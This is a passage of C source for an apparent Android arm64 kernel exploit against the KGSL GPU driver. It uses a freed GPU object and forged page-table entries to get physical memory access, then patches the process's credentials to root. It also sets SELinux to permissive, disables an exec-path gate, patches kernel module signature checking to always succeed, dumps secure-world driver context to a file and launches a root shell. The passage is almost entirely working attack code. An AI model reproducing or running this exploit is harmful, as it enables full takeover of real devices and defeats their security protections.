        if(ioctl(fd,IOCTL_GPUOBJ_ALLOC,&x)<0) break;
        pbid[pb++]=x.id; }
      for(int i=0;i<pb;i++){ struct kgsl_gpuobj_free f; memset(&f,0,sizeof f); f.id=pbid[i];
        ioctl(fd,IOCTL_GPUOBJ_FREE,&f); }
      printf("[0] pool pre-filled %d pages\n",pb*512); }

    struct kgsl_gpuobj_free ff; memset(&ff,0,sizeof ff); ff.id=id;
    ioctl(fd,IOCTL_GPUOBJ_FREE,&ff);
    munmap(v1,0x1000); munmap((void*)XP,ESIZE); munmap((void*)XC,ESIZE);
    struct kgsl_gpuobj_info qi; memset(&qi,0,sizeof qi); qi.id=id;
    int qr=ioctl(fd,IOCTL_GPUOBJ_INFO,&qi);
    printf("[2] destroyed=%d\n",qr!=0);

    /* PTE spray */
    int nreg=0;
    for(int r=0;r<NR;r++){
        void *p=mmap((void*)(RBASE+(unsigned long)r*RSTRIDE),RSTRIDE,
                     PROT_READ|PROT_WRITE,MAP_SHARED|MAP_ANONYMOUS|MAP_FIXED,-1,0);
        if(p==MAP_FAILED) break;
        /* arm64 signature: region-unique sparse present set over 512 8-byte
           PTEs. Sets {(29r+53i) mod 512} are distinct for distinct r. */
        memset(sigbits[r],0,64);
        for(int i=0;i<NSIG;i++){ int q=(29*r+53*i)&511;
            ((volatile uint32_t*)p)[q*1024]=0xAB000000u+(unsigned)r*256u+(unsigned)q;
            sigbits[r][q>>3]|=(unsigned char)(1u<<(q&7)); }
        /* Regions stay PROT_READ -- this is the flow that reached uid 0.  The proof forges ONLY the sw half and restores it, so it
           needs no protection change; the endgame's per-entry WMAP is what raises
           a single page to RW, and that mprotect is a real change, so
           change_pte_range -> set_pte_at regenerates the hw descriptor from our
           forged sw entry and the CPU can then read the mapped page. */
        mprotect(p,RSTRIDE,PROT_READ);
        nreg++;
    }
    printf("[3] sprayed %d regions\n",nreg);
    dump_vmflags();

    /* self-test the fault handler BEFORE touching anything */
    printf("[3d] guarded self-test 0xdeadb000 -> 0x%08x (must return quickly)\n",
           guarded_rd(0xdeadb000UL));

    /* arm64 forge proof: find a signature-matched page table, then alias one
       present entry over another and read back. All VAs are our own region;
       every change is restored. */
    int best_pi=-1,best_r=-1; static uint32_t pg[1024];
    for(int pi=0;pi<512 && best_pi<0;pi++){
        tel_page(Gorph+(uint64_t)pi*0x1000u, scg, 0x800u+(uint32_t)pi);
        uint32_t *w=(uint32_t*)scratch; unsigned char obs[64]; memset(obs,0,64);
        int present=0;
        for(int e=0;e<512;e++){ uint32_t lo=w[e*2];
            if(lo!=0u && (lo&3u)==3u){ obs[e>>3]|=(unsigned char)(1u<<(e&7)); present++; } }
        if(present==NSIG){
            for(int r=0;r<nreg;r++) if(!memcmp(obs,sigbits[r],64)){
                best_pi=pi; best_r=r; memcpy(pg,w,4096); break; }
        }
        if((pi&63)==63){ printf("[4p] scanned %d\n",pi+1); fflush(0); }
    }
    if(best_pi<0) park_forever("no signature match");
    unsigned long rb=RBASE+(unsigned long)best_r*RSTRIDE;
    uint64_t gpage=Gorph+(uint64_t)best_pi*0x1000u;
    printf("[5] owner page=%d region=%d rb=0x%lx\n",best_pi,best_r,rb);
    int ea=-1,eb=-1;
    for(int e=0;e<512;e++){ if(pg[e*2] && (pg[e*2]&3u)==3u){
        if(ea<0) ea=e; else if(eb<0){ eb=e; break; } } }
    uint32_t alo=pg[ea*2],ahi=pg[ea*2+1],blo=pg[eb*2],bhi=pg[eb*2+1];
    printf("[5] ea=%d lo=%08x hi=%08x | eb=%d lo=%08x hi=%08x\n",ea,alo,ahi,eb,blo,bhi);
    uint32_t ma=*(volatile uint32_t*)(rb+(unsigned long)ea*0x1000);
    uint32_t mb=*(volatile uint32_t*)(rb+(unsigned long)eb*0x1000);
    printf("[5] magic_a=%08x magic_b=%08x\n",ma,mb);
    if(!getenv("ALIAS")) park_forever("recon-only (ALIAS=1 to forge)");
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
    SETTLE();
    gw32(gpage+(uint64_t)eb*8u, alo, 0x900);
    gw32(gpage+(uint64_t)eb*8u+4u, ahi, 0x901);
    SETTLE();
    { tel_page(gpage, scg, 0x910); uint32_t *ww=(uint32_t*)scratch;
      printf("[5] readback eb lo=%08x hi=%08x (want lo=%08x hi=%08x)\n",
             ww[eb*2], ww[eb*2+1], alo, ahi); }
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    uint32_t m2=*(volatile uint32_t*)(rb+(unsigned long)eb*0x1000);
    printf("[5] forged-b=%08x magic_a=%08x %s\n",m2,ma,m2==ma?"ALIAS-OK":"ALIAS-NO");
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
    SETTLE();
    gw32(gpage+(uint64_t)eb*8u, blo, 0x902);
    gw32(gpage+(uint64_t)eb*8u+4u, bhi, 0x903);
    SETTLE();
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    uint32_t m3=*(volatile uint32_t*)(rb+(unsigned long)eb*0x1000);
    printf("[5] restored-b=%08x magic_b=%08x %s\n",m3,mb,m3==mb?"RESTORED":"RESTORE-FAIL");
    { /* kernel read test: forge eb -> page of selinux_enforcing */
      unsigned long kva=0xffffffc001507200UL;
      unsigned long pa=(kva-0xffffffc000000000UL+0x40000000UL);
      uint32_t klo=((uint32_t)pa & 0xFFFFF000u) | (alo & 0xFFFu);
      uint32_t khi=ahi;
      printf("[K] selinux va=%lx pa=%lx pte_lo=%08x hi=%08x\n",kva,pa,klo,khi);
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
      SETTLE();
      gw32(gpage+(uint64_t)eb*8u, klo, 0x920);
      gw32(gpage+(uint64_t)eb*8u+4u, khi, 0x921);
      SETTLE();
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
      unsigned char *kp=(unsigned char*)(rb+(unsigned long)eb*0x1000+(kva&0xFFF));
      printf("[K] selinux_enforcing value=%u %s\n",*(volatile uint32_t*)kp,
             (*(volatile uint32_t*)kp==1u)?"KREAD-OK":"KREAD-NO");
      /* restore the page by re-running the GPU restore after the test */
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
      SETTLE();
      gw32(gpage+(uint64_t)eb*8u, blo, 0x922);
      gw32(gpage+(uint64_t)eb*8u+4u, bhi, 0x923);
      SETTLE();
      mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    }
    SETTLE();
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ|PROT_WRITE);
    mprotect((void*)(rb+(unsigned long)eb*0x1000),0x1000,PROT_READ);
    uint32_t mr=guarded_rd((unsigned long)(rb+(unsigned long)eb*0x1000));
    printf("[5] restore-check=%08x magic_b=%08x %s\n",mr,mb,mr==mb?"RESTORED":"STILL-ARMED");
    /* ---- window self-check: map the window containing our own known magic
       page and verify the content through the bulk-filled PTEs ---- */
    { unsigned long aPA=alo&0xFFFFF000u;
      uint32_t B2=(uint32_t)(aPA&0xFFE00000u);
      uint32_t idx=(uint32_t)((aPA-B2)>>12);
      gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x6000u+((B2>>21)&0x7Fu));
      SETTLE();
      uint32_t got=*(volatile uint32_t*)(rb+(unsigned long)idx*0x1000);
      printf("[9] window-check B=%08x idx=%u expect=%08x got=%08x %s\n",
             B2,idx,ma,got,(got==ma)?"OK":"FAIL");
      gw_window(gpage,0,0,0,1,0x6800u+((B2>>21)&0x7Fu));
      SETTLE();
      if(got!=ma){ printf("[9] window mapping broken; parking\n");
                   park_forever("window mapping broken"); }
    }
    /* ---- physical task_struct finder + init_cred escalation ---- */
    static const uint64_t INIT_CRED = 0xffffffc0014e6490ULL;
    uint32_t startB=0x48800000u, endB=0x4cc00000u;
    { const char *e=getenv("START"); if(e) startB=(uint32_t)strtoul(e,0,0);
      e=getenv("END"); if(e) endB=(uint32_t)strtoul(e,0,0); }
    uint32_t mypid=getpid();
    uint32_t taskPA=0, winB=0; uint64_t credv=0;
    printf("[8] scan %08x-%08x pid=%u\n",startB,endB,mypid);
    for(uint32_t B=startB; B<endB && !taskPA; B+=0x200000u){
        printf("[8w] %08x\n",B); fflush(0);
        gw_window(gpage,B,alo&0xFFFu,ahi,0,0x4000u+((B>>21)&0x7Fu));
        /* force a TLB flush for the region: the scan reuses the same VAs for
           every window, so without this the CPU keeps stale translations */
        mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
        mprotect((void*)rb, RSTRIDE, PROT_READ);
        SETTLE();
        volatile unsigned char *w=(volatile unsigned char*)rb;
        int kv=0, cp=0;
        for(uint32_t o=0;o<0x200000u-0x1000u;o+=8u){
            uint64_t v=*(volatile uint64_t*)(w+o);
            if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
            kv++;
            uint64_t v2=*(volatile uint64_t*)(w+o+0xb8u);
            if(v2<0xffffffc000000000ULL||v2>=0xffffffc200000000ULL) continue;
            cp++;
            if(o<0xa00u) continue;
            uint32_t bo=o-0xa00u;
            if(bo+0xac0u>0x200000u) continue;
            if(*(volatile uint32_t*)(w+bo+0x3c8u)!=mypid) continue;
            taskPA=B+bo; winB=B; credv=v;
            printf("[8] TASK pa=%08x cred=%016llx pid=%u\n",
                   taskPA,(unsigned long long)v,mypid);
            break;
        }
        printf("[8k] %08x kv=%d cp=%d\n",B,kv,cp); fflush(0);

        /* comm locator: scan ALL occurrences in the window; page-cache copies
           of the binary name come first, real task_structs may be later */
        for(uint32_t c=0;c+8u<0x200000u && !taskPA;c++){
            if(!(w[c]=='k'&&w[c+1]=='g'&&w[c+2]=='s'&&w[c+3]=='l'&&
                 w[c+4]=='-'&&w[c+5]=='a'&&w[c+6]=='6'&&w[c+7]=='4')) continue;
            printf("[8c] %08x comm@%x\n",B,c); fflush(0);
            /* the comm field sits at a FIXED offset 0xf48 inside task_struct
               (learned from a pid-validated candidate); require it exactly,
               otherwise every page-cache copy of the name is a false hit */
            if(c<0x568u) continue;
            uint32_t bo=c-0x568u;
            if(bo+0xac0u>0x200000u) continue;
            uint64_t v=*(volatile uint64_t*)(w+bo+0xa00u);
            uint64_t v2=*(volatile uint64_t*)(w+bo+0xab8u);
            if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
            if(v2<0xffffffc000000000ULL||v2>=0xffffffc200000000ULL) continue;
            if(!pid_known(*(volatile uint32_t*)(w+bo+0x3c8u),mypid,kids,nk)) continue;
            taskPA=B+bo; winB=B; credv=v;
            printf("[8] TASK(comm@568) pa=%08x cred=%016llx\n",
                   taskPA,(unsigned long long)v);
        }
    }
    if(!taskPA){ gw_window(gpage,0,0,0,1,0x4C00u); SETTLE();
                 printf("[8] task not found in range\n"); }
    else {
        volatile unsigned char *w=(volatile unsigned char*)rb;
        uint32_t bo=taskPA-winB;
        mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
        uint32_t pidv=*(volatile uint32_t*)(w+bo+0x3c8u);
        printf("[8] pid_at_base=%u want=%u\n",pidv,mypid);
        /* LIVENESS: a freed task_struct of an old process with the same pid/comm
           survives in slab pages. Overwrite 4 comm bytes and read /proc/self/comm:
           only the live task changes its name. */
        int live=0;
        int cc=(int)(bo+0x568u);
        if((uint32_t)cc+8u>=0x200000u) cc=-1;
        if(pid_known(pidv,mypid,kids,nk) && cc>=0){
            w[cc]='z'; w[cc+1]='z'; w[cc+2]='z'; w[cc+3]='z';
            char cb[32]; char cpath[64]; memset(cb,0,sizeof cb);
            snprintf(cpath,sizeof cpath,"/proc/%u/comm",pidv);
            int cf=open(cpath,O_RDONLY);
            if(cf>=0){ ssize_t z=read(cf,cb,31); (void)z; close(cf); }
            live=(cb[0]=='z'&&cb[1]=='z'&&cb[2]=='z'&&cb[3]=='z');
            printf("[8] commtest pid=%u [%s] live=%d\n",pidv,cb,live);
        }
        int attempted=0, patchok=0;
        uint32_t g_mstart=0;
        if(pid_known(pidv,mypid,kids,nk) && live){
            /* SID-preserving escalation: patch the found task cred in place.
               uid family -> 0, caps -> ones; SELinux context untouched.
               fork() copies the cred, so the target (usually a child) itself
               becomes uid 0 and its proof loop fires. */
            uint64_t credv=*(volatile uint64_t*)(w+bo+0xa00u);
            printf("[C] live pid=%u credva=%016llx\n",pidv,(unsigned long long)credv);
            /* Self-calibrate the direct-map offset: empty list_heads inside a
               task_struct point at themselves, so qword@o == PAGE_OFFSET+base+o.
               base VA minus the known physical PA gives memstart_addr. */
            uint32_t cand[32]; int cnt[32]; int nc=0;
            for(uint32_t o=0;o<0xab0u;o+=8u){
                uint64_t v=*(volatile uint64_t*)(w+bo+o);
                uint64_t v2=*(volatile uint64_t*)(w+bo+o+8u);
                if(v!=v2) continue;   /* empty list_head: next==prev==self */
                if(v<0xffffffc000000000ULL||v>=0xffffffc200000000ULL) continue;
                uint32_t c=(uint32_t)(v-0xffffffc000000000ULL-o);
                int f=-1;
                for(int k=0;k<nc;k++) if(cand[k]==c){ f=k; break; }
                if(f<0 && nc<32){ cand[nc]=c; cnt[nc]=0; f=nc++; }
                if(f>=0) cnt[f]++;
            }
            uint32_t mstart=0x10000000u; int best=0;
            for(int k=0;k<nc;k++)
                if(cnt[k]>=3 && cnt[k]>best && cand[k]<=taskPA){
                    best=cnt[k]; mstart=taskPA-cand[k];
                }
            printf("[C] mstart=%08x base_hits=%d\n",mstart,best);
            g_mstart=mstart;
            uint64_t vaoff=credv-0xffffffc000000000ULL;
            uint32_t ms[4]; int nms=0;
            ms[nms++]=mstart;
            { const uint32_t alt[3]={0x10000000u,0u,0x40000000u};
              for(int a=0;a<3;a++){
                  int dup=0;
                  for(int k=0;k<nms;k++) if(ms[k]==alt[a]) dup=1;
                  if(!dup && nms<4) ms[nms++]=alt[a];
              } }
            int rooted=0;
            for(int t=0;t<nms && !rooted;t++){
                uint64_t pa=vaoff+(uint64_t)ms[t];
                uint64_t B2=pa&~0x1FFFFFULL;
                uint32_t off=(uint32_t)(pa-B2);
                printf("[C] map pa=%08llx ms=%08x\n",
                       (unsigned long long)pa,ms[t]);
                if(off+0x80u>0x200000u) continue;
                /* evict dirty CPU lines of the PTE page BEFORE the GPU rewrites
                   it, else a later mprotect writes stale PTEs back and every
                   candidate keeps reading the first window */
                SETTLE();
                gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x6200u+(uint32_t)t);
                /* real RO->RW transition: change_pte_range walks the fresh GPU
                   entries and pte_mkwrite()s them; VMA stays RW for the stores */
                mprotect((void*)rb, RSTRIDE, PROT_READ);
                mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
                SETTLE();
                volatile uint32_t *cp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
                uint32_t usage=cp[0];
                printf("[C] try pa=%08llx off=%x usage=%u w1=%u w2=%u\n",
                       (unsigned long long)pa,off,usage,cp[1],cp[2]);
                /* locate 8 consecutive uid/gid words all equal to 2000 (shell).
                   Layout-proof: cred->usage may be atomic_t (4 bytes) or
                   atomic_long_t (8 bytes) and CONFIG_DEBUG_CREDENTIALS inserts
                   fields before uid. */
                int ui=-1;
                for(int i=1;i<=12 && ui<0;i++){
                    if(cp[i]!=2000u) continue;
                    int ok=1;
                    for(int j=1;j<8;j++) if(cp[i+j]!=2000u){ ok=0; break; }
                    if(ok) ui=i;
                }
                /* fork() COPIES the cred (copy_creds -> prepare_creds: memcpy,
                   usage=1 -> 2), so a child cred has usage ~2. Require only a
                   live cred: freed creds have usage 0. */
                if(ui<0 || usage<1u || usage>0x10000u) continue;
                printf("[C] cred ids ui=%d: %u %u %u %u %u %u %u %u\n",ui,
                       cp[ui],cp[ui+1],cp[ui+2],cp[ui+3],
                       cp[ui+4],cp[ui+5],cp[ui+6],cp[ui+7]);
                /* uid family -> 0, keep GID family 2000: group access to the
                   0771 /data/local/tmp short-circuits in_group_p */
                cp[ui+0]=0; cp[ui+2]=0; cp[ui+4]=0; cp[ui+6]=0;
                /* first four cap sets (inh/permitted/effective/bset); safe even
                   when this cred has no cap_ambient, ambient stays 0 */
                for(int k=9;k<=16;k++) cp[ui+k]=0xffffffffu;
                SETTLE();
                int ok=(cp[ui]==0u && cp[ui+4]==0u && cp[ui+9]==0xffffffffu);
                printf("[C] patched uid=%u euid=%u fsgid=%u parent_uid=%d ok=%d\n",
                       cp[ui],cp[ui+4],cp[ui+7],getuid(),ok);
                if(ok){
                    rooted=1;
                    if(pidv==mypid && getuid()==0){
                        int f=open("/data/local/tmp/root_proof",O_WRONLY|O_CREAT|O_TRUNC,0644);
                        if(f>=0){ ssize_t z=write(f,"ROOT\n",5); (void)z; close(f); }
                        start_shell_now();
                    }
                    printf("[C] ROOT achieved (in-place cred, pid=%u)\n",pidv);
                }
            }
            attempted=1; patchok=rooted;
            if(!rooted) printf("[C] in-place patch failed\n");
            live=0;  /* the window was remapped to the cred page; skip the old path */
        }
        if(pid_known(pidv,mypid,kids,nk) && live){
            /* diagnostics: the child's real uid before/after, and a raw dump of
               the task_struct so the true cred field can be identified offline */
            char st[256]; char spath[64];
            snprintf(spath,sizeof spath,"/proc/%u/status",pidv);
            memset(st,0,sizeof st);
            { int sf=open(spath,O_RDONLY); if(sf>=0){ ssize_t z=read(sf,st,255); (void)z; close(sf);} }
            { char *up=strstr(st,"Uid:"); if(up){ char *nl=strchr(up,10); if(nl)*nl=0;
                  printf("[8] status-before %s\n",up); } }
            if(bo+0xc10u<0x200000u){
                for(uint32_t q=0x3c0;q<0xc00;q+=16)
                    printf("[D] %03x: %016llx %016llx\n",q,
                           (unsigned long long)*(volatile uint64_t*)(w+bo+q),
                           (unsigned long long)*(volatile uint64_t*)(w+bo+q+8));
            }
            volatile uint64_t *pr=(volatile uint64_t*)(w+bo+0xa00u);
            volatile uint64_t *pc=(volatile uint64_t*)(w+bo+0xab8u);
            printf("[8] before uid=%d cred=%016llx real=%016llx\n",
                   getuid(),(unsigned long long)*pr,(unsigned long long)*pc);
            int wf=0;
            if(sigsetjmp(jb,1)==0){ *pr=INIT_CRED; *pc=INIT_CRED; }
            else { wf=1; printf("[8] WRITE FAULT sig=%d code=%d\n",g_sig,g_code); }
            uint64_t chk=*pr, chk2=*pc;
            printf("[8] stored: cred=%016llx real=%016llx (want %016llx) %s\n",
                   (unsigned long long)chk,(unsigned long long)chk2,
                   (unsigned long long)INIT_CRED,
                   (!wf&&chk==INIT_CRED&&chk2==INIT_CRED)?"WRITE-OK":"WRITE-FAIL");
            printf("[8] after uid=%d euid=%d\n",getuid(),geteuid());
            memset(st,0,sizeof st);
            { int sf=open(spath,O_RDONLY); if(sf>=0){ ssize_t z=read(sf,st,255); (void)z; close(sf);} }
            { char *up=strstr(st,"Uid:"); if(up){ char *nl=strchr(up,10); if(nl)*nl=0;
                  printf("[8] status-after %s\n",up); } }
            { struct timespec ts2={0,500000000}; nanosleep(&ts2,NULL);
              memset(st,0,sizeof st);
              int sf2=open(spath,O_RDONLY);
              if(sf2>=0){ ssize_t z=read(sf2,st,255); (void)z; close(sf2); }
              { char *up2=strstr(st,"Uid:"); char *stt=strstr(st,"State:");
                if(up2){ char *nl=strchr(up2,10); if(nl)*nl=0;
                    printf("[8] status-late %s\n",up2); }
                if(stt){ char *nl=strchr(stt,10); if(nl)*nl=0;
                    printf("[8] state-late %s\n",stt); }
                else printf("[8] late: /proc/%u gone\n",pidv); }
            }
            if(getuid()==0){
                int f=open("/data/local/tmp/root_proof",O_WRONLY|O_CREAT|O_TRUNC,0644);
                if(f>=0){ ssize_t z=write(f,"ROOT\n",5); (void)z; close(f); }
                printf("[8] ROOT achieved\n");
            }
            /* the escalated task is usually a CHILD: watch for its proof file */
            { int got=0;
              for(int w=0;w<30 && !got;w++){
                  struct timespec ts={0,100000000}; nanosleep(&ts,NULL);
                  int pf=open("/data/local/tmp/root_proof",O_RDONLY);
                  if(pf>=0){ close(pf); got=1; }
              }
              if(got) printf("[8] ROOT achieved (child proof)\n");
            }
        } else {
            if(patchok) { /* root achieved above; nothing to report */ }
            else if(attempted) printf("[8] patch attempted; no root\n");
            else { printf("[8] stale/mismatch -> no write\n");
                   printf("[8] task not found in range\n"); }
        }
        /* ---- push further: SELinux permissive through the same phys write.
           selinux_enforcing VA offset 0x1507200 (recovered vmlinux);
           PA = offset + memstart_addr (self-calibrated above).  Gate on
           reading 1 before writing, so a wrong symbol/offset is harmless. */
        if(g_mstart){
            uint64_t sv=(uint64_t)0x1507200u+(uint64_t)g_mstart;
            uint64_t B2=sv&~0x1FFFFFULL;
            uint32_t off=(uint32_t)(sv-B2);
            printf("[X] selinux phys=%08llx\n",(unsigned long long)sv);
            SETTLE();
            gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7000u);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
            mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
            SETTLE();
            volatile uint32_t *sp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
            uint32_t cur=*sp;
            printf("[X] selinux_enforcing=%u\n",cur);
            if(cur==1u){
                *sp=0; SETTLE();
                printf("[X] selinux_enforcing now=%u (permissive)\n",*sp);
            } else if(cur==0u){
                printf("[X] already permissive\n");
            } else {
                printf("[X] unexpected value -> not writing\n");
            }
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        /* ---- PathTrust: root exec from non-trusted mounts (/data, /dev) is
           blocked with EPERM by pathtrust_bprm_set_creds.  The gate is the
           global int pathtrust_enforce, VA offset 0x1508fc8 (ldr at
           pathtrust_bprm_set_creds+0x110: ffffffc001508000+0xfc8).  Zero it
           through the same physical window so the rooted shell can exec a
           probe from /data.  Gate on reading 1. */
        if(g_mstart){
            uint64_t pv=(uint64_t)0x1508fc8u+(uint64_t)g_mstart;
            uint64_t B2=pv&~0x1FFFFFULL;
            uint32_t off=(uint32_t)(pv-B2);
            printf("[P] pathtrust phys=%08llx\n",(unsigned long long)pv);
            SETTLE();
            gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7200u);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
            mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
            SETTLE();
            volatile uint32_t *pp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
            uint32_t cur=*pp;
            printf("[P] pathtrust_enforce=%u\n",cur);
            if(cur==1u){
                *pp=0; SETTLE();
                printf("[P] pathtrust_enforce now=%u (root exec from /data)\n",*pp);
            } else if(cur==0u){
                printf("[P] already disabled\n");
            } else {
                printf("[P] unexpected value -> not writing\n");
            }
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        /* ---- module signature gate: mod_verify_sig @ VA offset 0x124d30.
           Patch the prologue to mov w0,#0 ; ret so mod_verify_sig() returns
           success for any module, then churn caches so the instruction fetch
           sees the physically written code.  Gate on the original prologue
           (stp x29,x30,[sp,#-0xa0]! = 0xa9b67bfd) so a wrong address is a
           no-op read. */
        if(g_mstart){
            uint64_t mv=(uint64_t)0x124d30u+(uint64_t)g_mstart;
            uint64_t B2=mv&~0x1FFFFFULL;
            uint32_t off=(uint32_t)(mv-B2);
            printf("[M] mod_verify_sig phys=%08llx\n",(unsigned long long)mv);
            SETTLE();
            gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7400u);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
            mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
            SETTLE();
            volatile uint32_t *mp=(volatile uint32_t*)((volatile unsigned char*)rb+off);
            printf("[M] prologue=%08x %08x\n",mp[0],mp[1]);
            if(mp[0]==0xa9b67bfdu){
                mp[0]=0x52800000u; /* mov w0,#0 */
                mp[1]=0xd65f03c0u; /* ret */
                SETTLE();
                printf("[M] patched\n");
                { size_t big=(48u<<20); unsigned char *p2=(unsigned char*)malloc(big);
                  if(p2){ for(size_t i=0;i<big;i+=64) p2[i]=(unsigned char)i;
                          for(size_t i=0;i<big;i+=64){ volatile unsigned char v=p2[i]; (void)v; }
                          free(p2); printf("[M] churn done\n"); }
                  else printf("[M] churn malloc failed\n"); }
            } else {
                printf("[M] unexpected prologue, not writing\n");
            }
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        /* ---- dump candidate BIDE driver ctx globals (bide_tz.c).
           struct _tz_globals { handle; tz { nonce {session[64]; counter}; ... } }
           so ctx+0 is the qseecom handle and ctx+8..0x4f holds session+counter. */
        if(g_mstart){
            static const uint32_t CVA[9]={0x0162af18u,0x0197c6f0u,0x0197c720u,
                0x0197c880u,0x0197c8a0u,0x0197c998u,0x0197c9a0u,0x0197ca28u,0x0197ca50u};
            int df=open("/data/local/tmp/bide_ctx.bin",O_WRONLY|O_CREAT|O_TRUNC,0644);
            for(int i=0;i<9;i++){
                uint64_t v=(uint64_t)CVA[i]+(uint64_t)g_mstart;
                uint64_t B2=v&~0x1FFFFFULL;
                uint32_t off=(uint32_t)(v-B2);
                SETTLE();
                gw_window(gpage,B2,alo&0xFFFu,ahi,0,0x7100u+(uint32_t)i);
                mprotect((void*)rb, RSTRIDE, PROT_READ);
                mprotect((void*)rb, RSTRIDE, PROT_READ|PROT_WRITE);
                SETTLE();
                volatile unsigned char *bp=(volatile unsigned char*)rb+off;
                uint64_t q0=*(volatile uint64_t*)(bp);
                uint64_t cnt=*(volatile uint64_t*)(bp+0x48u);
                printf("[B] i=%d vaoff=%08x q0=%016llx cnt=%llu\n",
                       i,CVA[i],(unsigned long long)q0,(unsigned long long)cnt);
                if(df>=0){
                    uint32_t hdr[2]={(uint32_t)i,CVA[i]};
                    ssize_t z=write(df,hdr,8); (void)z;
                    z=write(df,(const void*)bp,0x100); (void)z;
                }
            }
            if(df>=0) close(df);
            mprotect((void*)rb, RSTRIDE, PROT_READ);
        }
        mprotect((void*)rb, RSTRIDE, PROT_READ);
        gw_window(gpage,0,0,0,1,0x5000u);
        SETTLE();
        printf("[8] disarmed\n");
    }
    park_forever("kernel read test done");
}
